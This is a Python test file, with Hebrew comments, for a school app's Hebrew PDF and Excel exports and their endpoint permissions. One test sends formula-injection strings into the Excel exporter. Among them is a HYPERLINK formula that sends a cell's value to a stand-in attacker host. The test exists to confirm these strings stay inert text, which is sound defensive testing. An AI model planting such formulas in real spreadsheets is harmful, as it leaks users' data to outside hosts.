"""109: הפקת PDF בעברית RTL וייצוא לאקסל, והרשאות על נקודות הקצה שמייצאות."""
import io

import pytest
from openpyxl import load_workbook
from pypdf import PdfReader

from app.models import MakeupSlot
from app.services.excel import XLSX_MIME, table_xlsx
from app.services.pdf import TableSection, _fit, _font, merge_pdfs, rtl, table_pdf

HEADERS = ["שם", "ת\"ז", "כיתה"]
ROWS = [["אסתי כהן", "123456782", "יב 1"], ["רחל לוי", "000000018", "יג 2"]]


# ---------------- PDF ----------------

def test_rtl_reorders_hebrew_for_drawing():
    assert rtl("שלום") == "םולש"
    # מספרים נשארים משמאל לימין, והמשפט כולו מימין לשמאל
    assert rtl("כיתה 12") == "12 התיכ"
    assert rtl("") == "" and rtl(None) == ""
    assert rtl(5) == "5"


def test_pdf_is_created_with_hebrew_title_and_table():
    data = table_pdf(TableSection("רשימת תלמידות", HEADERS, ROWS, "שנת הלימודים תשפ\"ז"))
    assert data.startswith(b"%PDF")
    reader = PdfReader(io.BytesIO(data))
    assert len(reader.pages) == 1
    text = reader.pages[0].extract_text()
    for word in ("רשימת", "תלמידות", "אסתי", "כהן", "123456782", "כיתה"):
        assert word in text
    # הגופן העברי מוטמע בקובץ (אחרת העברית לא תוצג במחשב בלי הגופן)
    fonts = reader.pages[0]["/Resources"]["/Font"]
    assert any("DejaVu" in str(f.get_object()["/BaseFont"]) for f in fonts.values())


def test_pdf_long_table_breaks_pages_and_repeats_header():
    rows = [[f"תלמידה {i}", str(i), "יב"] for i in range(80)]
    reader = PdfReader(io.BytesIO(table_pdf(TableSection("רשימה ארוכה", HEADERS, rows))))
    assert len(reader.pages) >= 3
    assert "כיתה" in reader.pages[1].extract_text()  # שורת הכותרות חוזרת בכל עמוד


def test_pdf_each_section_starts_new_page_and_empty_table_has_message():
    data = table_pdf([TableSection("א", HEADERS, ROWS), TableSection("ב", HEADERS, [])])
    reader = PdfReader(io.BytesIO(data))
    assert len(reader.pages) == 2
    assert "אין נתונים להצגה" in reader.pages[1].extract_text()


def test_long_cell_is_truncated_to_column_width():
    _font()
    s = "שם ארוך מאוד " * 20
    out = _fit(s, 100, 11)
    assert out.endswith("…") and len(out) < len(s)
    assert _fit("קצר", 100, 11) == "קצר"


def test_merge_pdfs_keeps_order_and_skips_invalid():
    a = table_pdf(TableSection("א", HEADERS, ROWS))
    b = table_pdf([TableSection("ב", HEADERS, ROWS), TableSection("ג", HEADERS, ROWS)])
    merged = PdfReader(io.BytesIO(merge_pdfs([a, b"not a pdf", b])))
    assert len(merged.pages) == 3
    with pytest.raises(Exception):
        merge_pdfs([a, b"not a pdf"], skip_invalid=False)


# ---------------- אקסל ----------------

def test_excel_has_hebrew_headers_rtl_and_rows():
    data = table_xlsx(HEADERS, ROWS, sheet_title="רשימת תלמידות")
    wb = load_workbook(io.BytesIO(data))
    ws = wb.active
    assert ws.title == "רשימת תלמידות"
    assert ws.sheet_view.rightToLeft is True
    assert [c.value for c in ws[1]] == HEADERS
    assert ws["A1"].font.b is True
    assert ws.freeze_panes == "A2"
    assert [c.value for c in ws[2]] == ROWS[0]
    assert ws.max_row == 3


def test_excel_sheet_title_is_sanitized():
    ws = load_workbook(io.BytesIO(table_xlsx(HEADERS, [], sheet_title="דוח/חובות: " + "x" * 40))).active
    assert "/" not in ws.title and ":" not in ws.title and len(ws.title) <= 31


@pytest.mark.parametrize("text", ['=HYPERLINK("http://evil.example/?x="&A2,"לחצי")', "+1+1", "-1+1", "@SUM(A1)",
                                  "\t=1+1", "\r=1+1"])
def test_excel_text_that_looks_like_formula_stays_text(text):
    """FIX32 (#284): טקסט של משתמשת לא נשמר כנוסחה פעילה, והערך עצמו לא משתנה."""
    ws = load_workbook(io.BytesIO(table_xlsx(["שם"], [[text]]))).active
    # XML שומר CR כ-LF; מה שחשוב הוא שהתו הראשון לא נעלם והתא לא הפך לנוסחה
    assert ws["A2"].data_type == "s" and ws["A2"].value.replace("\n", "\r") == text
    assert ws["A2"].quotePrefix is True  # גם עריכה של התא באקסל לא תהפוך אותו לנוסחה


def test_excel_numbers_dates_and_plain_text_untouched():
    from datetime import date
    ws = load_workbook(io.BytesIO(table_xlsx(["a", "b", "c", "d", "e"], [[-5, 3.5, date(2026, 12, 1), "אסתי", None]]))).active
    assert [c.value for c in ws[2]][:2] == [-5, 3.5]
    # עמודת תאריך מתפצלת לעברי (טקסט) וללועזי (תאריך אמיתי), ולכן השאר זזות עמודה אחת שמאלה (FIX80)
    assert [c.value for c in ws[1]] == ["a", "b", "c (עברי)", "c (לועזי)", "d", "e"]
    assert ws["C2"].value == "כ״א כסלו תשפ״ז"
    assert ws["D2"].is_date and ws["D2"].value.date() == date(2026, 12, 1)
    assert ws["E2"].value == "אסתי" and ws["E2"].quotePrefix is False
    assert ws["F2"].value is None


# ---------------- נקודות קצה והרשאות לכל תפקיד ----------------

@pytest.fixture()
def held_slot(db):
    return db.query(MakeupSlot).order_by(MakeupSlot.date).first().id


# ערכת המועד, רשימת הנבחנות ותבנית התוצאות (M5, #158): tests/test_makeup_day.py


@pytest.mark.parametrize("path", ["/api/reports/old-debts?export=true"])
@pytest.mark.parametrize("user,code", [
    ("sara", 200), ("miriam", 200), ("leah", 200), ("talmida", 403),
])
def test_report_exports_permissions(client, as_, path, user, code):
    r = client.get(path, headers=as_(user))
    assert r.status_code == code
    if code == 200:
        assert r.headers["content-type"] == XLSX_MIME
        ws = load_workbook(io.BytesIO(r.content)).active
        assert ws.sheet_view.rightToLeft is True
        assert all(isinstance(c.value, str) and c.value for c in ws[1])


def test_exports_require_login(client, held_slot):
    assert client.get(f"/api/makeup-sessions/{held_slot}/examinees.xlsx").status_code == 401
    assert client.get("/api/reports/old-debts?export=true").status_code == 401
